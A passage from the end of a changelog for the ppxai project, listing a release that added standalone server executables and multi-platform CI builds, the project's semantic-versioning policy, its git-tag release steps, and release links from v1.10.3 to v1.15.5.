- Standalone `ppxai-server` executables for all platforms (no Python required)
- Automated GitHub Actions CI/CD for multi-platform builds:
  - macOS ARM64 & Intel
  - Linux AMD64
  - Windows

---

## Earlier Versions

See [ROADMAP.md](ROADMAP.md) for historical release information.

---

## Versioning

ppxai follows [Semantic Versioning](https://semver.org/):
- **MAJOR** version for incompatible API changes
- **MINOR** version for new functionality in a backwards compatible manner
- **PATCH** version for backwards compatible bug fixes

## Release Process

1. Update version in `pyproject.toml` and `vscode-extension/package.json`
2. Update CHANGELOG.md with release notes
3. Update ROADMAP.md to move release from "Next" to "Current"
4. Create git tag: `git tag -a v1.x.x -m "Release v1.x.x"`
5. Push tag: `git push origin v1.x.x`
6. GitHub Actions automatically builds and creates release

[1.15.5]: https://github.com/rcconsult/ppxai/releases/tag/v1.15.5
[1.15.4]: https://github.com/rcconsult/ppxai/releases/tag/v1.15.4
[1.15.3]: https://github.com/rcconsult/ppxai/releases/tag/v1.15.3
[1.15.2]: https://github.com/rcconsult/ppxai/releases/tag/v1.15.2
[1.15.1]: https://github.com/rcconsult/ppxai/releases/tag/v1.15.1
[1.15.0]: https://github.com/rcconsult/ppxai/releases/tag/v1.15.0
[1.14.2]: https://github.com/rcconsult/ppxai/releases/tag/v1.14.2
[1.14.1]: https://github.com/rcconsult/ppxai/releases/tag/v1.14.1
[1.14.0]: https://github.com/rcconsult/ppxai/releases/tag/v1.14.0
[1.13.10]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.10
[1.13.9]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.9
[1.13.8]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.8
[1.13.7]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.7
[1.13.6]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.6
[1.13.5]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.5
[1.13.4]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.4
[1.13.3]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.3
[1.13.2]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.2
[1.13.1]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.1
[1.13.0]: https://github.com/rcconsult/ppxai/releases/tag/v1.13.0
[1.12.5]: https://github.com/rcconsult/ppxai/releases/tag/v1.12.5
[1.12.4]: https://github.com/rcconsult/ppxai/releases/tag/v1.12.4
[1.12.3]: https://github.com/rcconsult/ppxai/releases/tag/v1.12.3
[1.12.2]: https://github.com/rcconsult/ppxai/releases/tag/v1.12.2
[1.12.1]: https://github.com/rcconsult/ppxai/releases/tag/v1.12.1
[1.12.0]: https://github.com/rcconsult/ppxai/releases/tag/v1.12.0
[1.11.9]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.9
[1.11.8]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.8
[1.11.7]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.7
[1.11.6]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.6
[1.11.5]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.5
[1.11.4]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.4
[1.11.3]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.3
[1.11.2]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.2
[1.11.1]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.1
[1.11.0]: https://github.com/rcconsult/ppxai/releases/tag/v1.11.0
[1.10.8]: https://github.com/rcconsult/ppxai/releases/tag/v1.10.8
[1.10.7]: https://github.com/rcconsult/ppxai/releases/tag/v1.10.7
[1.10.6]: https://github.com/rcconsult/ppxai/releases/tag/v1.10.6
[1.10.5]: https://github.com/rcconsult/ppxai/releases/tag/v1.10.5
[1.10.4]: https://github.com/rcconsult/ppxai/releases/tag/v1.10.4
[1.10.3]: https://github.com/rcconsult/ppxai/releases/tag/v1.10.3
